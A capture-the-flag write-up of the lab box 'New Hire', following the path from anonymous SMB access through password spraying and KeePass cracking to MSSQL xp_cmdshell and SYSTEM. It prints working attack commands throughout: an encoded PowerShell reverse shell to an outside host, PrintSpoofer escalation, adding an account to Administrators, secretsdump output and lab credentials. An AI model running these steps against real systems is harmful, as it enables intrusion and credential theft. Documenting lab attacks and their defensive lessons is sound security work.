---
layout: post
title: "nighthawk - HackSmarter - New Hire"
date: 2026-12-07
description: "Anonymous HR share, an onboarding email with the temporary password, a KeePass DB in IT, then MSSQL IMPERSONATE on sa to xp_cmdshell, PrintSpoofer, and an LSA secret."
---

## Description

Standalone Windows box, no domain, no starting credentials — just an SMB service that answers
null sessions. `WIN-0MTGMLVOBBO` (`10.1.49.67`, Windows Server 2022 Build 20348) hosts an
SMB file server *and* a SQL Server 2025 Express instance, and the path goes through both.

```text
anonymous session ──▶ HR share ──▶ employees.eml ──▶ MegaCorp2026!
                      │                                │
                      │                          spray ──▶ tim.torner, jose.castillo
                      │                                          │
                      └──▶ IT share (tim only) ──▶ Database.kdb ──▶ "princess"
                                                    │
                              fred.green + legacyadmin ──▶ WinRM ──▶ MSSQL
                                                    │
                            IMPERSONATE sa ──▶ xp_cmdshell ──▶ sysadmin
                                                    │
                         SeImpersonate ──▶ PrintSpoofer ──▶ SYSTEM ──▶ SAM + LSA secrets
```

## Enumeration

The machine is in a workgroup (`domain` equals the hostname), SMB signing is off, and a null
session authenticates as `Guest`:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire]
└─$ nxc smb 10.1.49.67 -u anonymous -p ''
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\anonymous: (Guest)

┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire]
└─$ nxc smb 10.1.49.67 -u anonymous -p '' --shares
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\anonymous: (Guest)
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  Share      Permissions    Remark
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  -----      -----------    ------
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  ADMIN$                    Remote Admin
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  C$                        Default share
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  HR         READ
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  IPC$       READ           Remote IPC
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  IT
```

![](/assets/img/hacksmarter/newhire/01.webp)

`HR` is world-readable and `IT` is visible but not readable — the shape of the puzzle is
already clear.

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire]
└─$ smbclient \\\\10.1.49.67\\HR -N
smb: \> dir
  employees.eml
  New_Employees.pdf
  PerformanceReport.pdf
  Recommendation.doc
smb: \> mget *
[*] Downloading employees.eml
[*] Downloading New_Employees.pdf
[*] Downloading PerformanceReport.pdf
[*] Downloading Recommendation.doc
```

![](/assets/img/hacksmarter/newhire/02.webp)
![](/assets/img/hacksmarter/newhire/03.webp)

## Initial access — the email nobody meant to publish

```eml
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire]
└─$ cat employees.eml
From: Fred Green <fred.green@megacorp.com>
To: Lynda Smith <lynda.smith@megacorp.com>
Subject: Employees
Date: Thu, 21 May 2026 10:15:00 -0600
MIME-Version: 1.0
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: 7bit

Accounts for new employees have been set up, temporary password is MegaCorp2026!

They will have to change the password once they login.
```

One password, "must be changed on first login", sitting in an anonymously readable share.

Enumerate the accounts a null session will give up, then spray:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire]
└─$ nxc smb 10.1.49.67 -u anonymous -p '' --rid-brute
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  500: WIN-0MTGMLVOBBO\Administrator (SidTypeUser)
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  501: WIN-0MTGMLVOBBO\Guest (SidTypeUser)
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  1000: WIN-0MTGMLVOBBO\tim.torner (SidTypeUser)
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  1001: WIN-0MTGMLVOBBO\jose.castillo (SidTypeUser)
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  1002: WIN-0MTGMLVOBBO\fred.green (SidTypeUser)
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  1003: WIN-0MTGMLVOBBO\SQLServer2005SQLBrowserUser$WIN-0MTGMLVOBBO (SidTypeAlias)
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  1005: WIN-0MTGMLVOBBO\sysadmin (SidTypeUser)
```

![](/assets/img/hacksmarter/newhire/04.webp)

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire]
└─$ nxc smb 10.1.49.67 -u users.txt -p 'MegaCorp2026!' --continue-on-success
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026!
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\jose.castillo:MegaCorp2026!
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  [-] WIN-0MTGMLVOBBO\fred.green:MegaCorp2026! STATUS_LOGON_FAILURE
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  [-] WIN-0MTGMLVOBBO\sysadmin:MegaCorp2026! STATUS_LOGON_FAILURE
```

![](/assets/img/hacksmarter/newhire/05.webp)

Two hires who never rotated the temporary password. Now the interesting question: which of
them can reach `IT`?

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire]
└─$ nxc smb 10.1.49.67 -u tim.torner -p 'MegaCorp2026!' --shares
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026!
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  IT         READ
```

![](/assets/img/hacksmarter/newhire/06.webp)

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire]
└─$ nxc smb 10.1.49.67 -u jose.castillo -p 'MegaCorp2026!' --shares
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\jose.castillo:MegaCorp2026!
SMB  10.1.49.67  445  WIN-0MTGMLVOBBO  IT
```

![](/assets/img/hacksmarter/newhire/07.webp)

`tim.torner` reads `IT`; `jose.castillo` sees the share and gets a denial. Same password, same
"new employee" group — different ACL. That one distinction is the whole escalation.

## KeePass in the IT share

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire/IT]
└─$ impacket-smbclient tim.torner@10.1.49.67
# use IT
# ls
drw-rw-rw-          0  Thu May 21 18:24:31 2026 .
drw-rw-rw-          0  Sun Aug 30 20:26:19 2026 ..
-rw-rw-rw-    2659594  Thu May 21 18:03:10 2026 cisco_b_install-guide.pdf
-rw-rw-rw-       1996  Thu May 21 18:45:56 2026 Database.kdb
-rw-rw-rw-     450593  Thu May 21 18:03:10 2026 Exchange_migration.pdf
-rw-rw-rw-      833472  Wed Apr 12 00:16:07 2023 PsExec64.exe
-rw-rw-rw-     1483040  Wed Dec 13 16:04:34 2023 putty.exe
-rw-rw-rw-      1202680  Sat Dec 22 02:27:27 2018 readerdc_es_xa_crd_install.exe
-rw-rw-rw-       90831  Thu May 21 18:03:10 2026 Service proposal.pdf
# mget *
[*] Downloading cisco_b_install-guide.pdf
[*] Downloading Database.kdb
[*] Downloading Exchange_migration.pdf
[*] Downloading PsExec64.exe
[*] Downloading putty.exe
[*] Downloading readerdc_es_xa_crd_install.exe
```

![](/assets/img/hacksmarter/newhire/08.webp)

`Database.kdb` is a KeePass vault. `keepass2john` + hashcat, mode `13400`:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire/IT]
└─$ keepass2john Database.kdb > hash.txt

┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire/IT]
└─$ hashcat -m 13400 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
...
Status...........: Cracked
...
$keepass$*1*600000*0*0d9870a69b6e6425d3168155477ba307*c80096d4bd375da8698c040bf84ec510fa779aab3b765e7f05cea5a8aaeb4bf*4dbf3321dfd9dba6b57c893c3962f72d*b41fe8996743fcf662b47e9424bfe870e6118f7fd361567a085a5585e91a69fa*1*1872*a2a5f56dc9e...
```

![](/assets/img/hacksmarter/newhire/09.webp)

One word, from `rockyou.txt`, six seconds at 123 H/s — `princess`:

![](/assets/img/hacksmarter/newhire/10.webp)

Three entries, and the vault is only as strong as its password:

```text
Group      Title         Username       Password
Windows    Fred Green                   7ERRI9Q0YEfvJYF
Windows    testaccount   testaccount    noodlebooger90000
Windows    legacyadmin   legacyadmin    hrCrazh5zKagLPQiD6wM
```

![](/assets/img/hacksmarter/newhire/11.webp)

## Foothold — WinRM as fred.green

`fred.green` is the account that sent the onboarding email, and his password opens WinRM:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire/IT]
└─$ nxc winrm 10.1.49.67 -u fred.green -p '7ERRI9Q0YEfvJYF'
WINRM  10.1.49.67  5985  WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO)
WINRM  10.1.49.67  5985  WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\fred.green:7ERRI9Q0YEfvJYF (Pwn3d!)
```

![](/assets/img/hacksmarter/newhire/12.webp)

First look from inside. `1433` is listening locally, alongside SQL Browser and the usual
WinRM/SMB/RDP:

```bat
C:\Users\fred.green>netstat -ano
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       908
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:1433           0.0.0.0:0              LISTENING       3864
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       804
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
```

![](/assets/img/hacksmarter/newhire/13.webp)

## MSSQL — IMPERSONATE sa

Because we are already on the box as a Windows user, we don't need a SQL password at all:
`-E` uses the current Windows token, and `-C` trusts the self-signed certificate.

```bat
C:\Users\fred.green>sqlcmd -S 10.1.49.67 -E -C -Q "SELECT @@version;"

Microsoft SQL Server 2025 (RTM) - 17.0.1000.7 (X64)
        Oct 21 2025 12:05:57
        Copyright (C) 2025 Microsoft Corporation
        Express Edition (64-bit) on Windows Server 2022 Standard Evaluation 10.0 <X64> (Build 20348: ) (Hypervisor)
```

![](/assets/img/hacksmarter/newhire/14.webp)

`fred.green` is not a sysadmin — but he doesn't need to be. Check who he can *become*:

```sql
SELECT pr.name AS grantee, perm.permission_name, target.name AS target_login
FROM sys.server_permissions perm
JOIN sys.server_principals pr ON perm.grantee_principal_id = pr.principal_id
JOIN sys.server_principals target ON perm.major_id = target.principal_id
WHERE perm.permission_name = 'IMPERSONATE';
```

```shell
C:\Users\fred.green>sqlcmd -S 10.1.49.67 -E -C -d master -i C:\Users\fred.green\sqlcmd.sql
grantee                    permission_name    target_login
-------------------------  -----------------  ------------
WIN-0MTGMLVOBBO\fred.green IMPERSONATE        sa
```

![](/assets/img/hacksmarter/newhire/15.webp)

`EXECUTE AS LOGIN = 'sa'` then turns the standard user into a database sysadmin, and
`xp_cmdshell` turns that into an OS command:

```sql
EXECUTE AS LOGIN = 'sa';
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC master..xp_cmdshell 'whoami';
```

```shell
C:\Users\fred.green>sqlcmd -S 10.1.49.67 -E -C -d master -i C:\Users\fred.green\exploit.sql
Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
output
------------------------------------------------------------------------------------------------------------------------------------
win-0mtgmlvobbo\sysadmin
NULL
```

![](/assets/img/hacksmarter/newhire/16.webp)

`xp_cmdshell` runs as the SQL Server service account, `sysadmin`. A PowerShell reverse shell
in base64 through the same primitive:

```sql
EXECUTE AS LOGIN = 'sa';
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC master..xp_cmdshell 'powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMgAwADAALgAxADMANAAuADYAOAAiACwANAA0ADMAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA';
```

![](/assets/img/hacksmarter/newhire/17.webp)

## Privilege escalation — SeImpersonate

```text
whoami
win-0mtgmlvobbo\sysadmin

PS C:\Windows\system32> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

![](/assets/img/hacksmarter/newhire/18.webp)

`SeImpersonatePrivilege` on a service account is the classic potato setup. `PrintSpoofer64.exe`
was already in `C:\Users\Public`:

```powershell
PS C:\Users\public> .\PrintSpoofer64.exe -i -cmd "whoami"
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
nt authority\system
```

![](/assets/img/hacksmarter/newhire/19.webp)

SYSTEM is nice, but it's local. Adding `fred.green` to `Administrators` is the durable,
reportable outcome — it survives reboots and the analyst's own tooling:

```powershell
PS C:\Users\public> .\PrintSpoofer64.exe -i -cmd "net localgroup Administrators fred.green /add"
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
The command completed successfully.
```

![](/assets/img/hacksmarter/newhire/20.webp)

And a SYSTEM shell through the same tool, for good measure:

```powershell
PS C:\Users\public> .\PrintSpoofer64.exe -i -cmd "c:\users\fred.green\rain.exe"
[+] New Reverse Shell => WIN-0MTGMLVOBBO 10.1.49.67 Microsoft_Windows_Server_2022_Standard_Evaluation-x64-based_PC nt authority\system Session ID <4>

C:\Windows\system32>whoami
nt authority\system
```

![](/assets/img/hacksmarter/newhire/21.webp)

### Harvesting what's left

With Administrator rights in hand, the local SAM and LSA secrets come out in one command:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/New-Hire]
└─$ impacket-secretsdump Administrator@10.1.49.67
[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0x665e136436fe11a241de73d90c93f4f7
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::
tim.torner:1000:aad3b435b51404eeaad3b435b51404ee:d8aaa3e4ef6e55d0c351de96500d0743:::
jose.castillo:1001:aad3b435b51404eeaad3b435b51404ee:d8aaa3e4ef6e55d0c351de96500d0743:::
fred.green:1002:aad3b435b51404eeaad3b435b51404ee:07b275395a26e0e3379f2ef7fccce6ba:::
sysadmin:1005:aad3b435b51404eeaad3b435b51404ee:e5d689efab91399cbd5eb60575bfdb34:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] DPAPI_SYSTEM
...
[*] $MSSQL_SQLEXPRESS
sysadmin:RRxcgEJSpZPnQAR90
[*] Cleaning up...
[*] Stopping service RemoteRegistry
```

![](/assets/img/hacksmarter/newhire/22.webp)

The LSA secret `$MSSQL_SQLEXPRESS` stores the SQL Server service account password in
cleartext: `sysadmin:RRxcgEJSpZPnQAR90`.

Note the hashes for `tim.torner` and `jose.castillo` are identical — the same temporary
password, still in place, on two accounts.

## Takeaways

- **Anonymous SMB is still a foothold in 2026.** A null session got a share listing, and the
  `HR` share it could read contained a live temporary password. No credential was ever
  guessed for the first step; it was published.
- **"Temporary password, must change at first login" is a control that only works if it's
  enforced.** `tim.torner` and `jose.castillo` still had `MegaCorp2026!` — the SAM hashes in
  the final dump are byte-identical. Enforce rotation at the directory level, not in an email.
- **One shared password, two different ACLs.** The escalation wasn't the credential, it was
  that `tim.torner` could read `IT` and `jose.castillo` couldn't. A single readable file
  (`Database.kdb`) collapsed the rest of the box.
- **A KeePass vault is exactly as strong as one word from rockyou.** `princess` in six seconds
  yields the domain-adjacent credentials for `fred.green` *and* a `legacyadmin` account. Vaults
  belong behind a strong master password + key file, not a memorised dictionary word.
- **MSSQL `IMPERSONATE` is privilege escalation without a password.** `fred.green` was not a
  sysadmin login; he was merely allowed to become `sa`, which made `xp_cmdshell` a one-liner.
  Audit `sys.server_permissions` for `IMPERSONATE` and treat it as sysadmin-equivalent.
- **`-E` turns a Windows user into a database user.** Because the SQL instance trusts Windows
  authentication, any account that reaches the box can connect and try to impersonate. Combined
  with `SeImpersonatePrivilege` on the SQL service account, the box went to SYSTEM without a
  single memory-corruption bug.
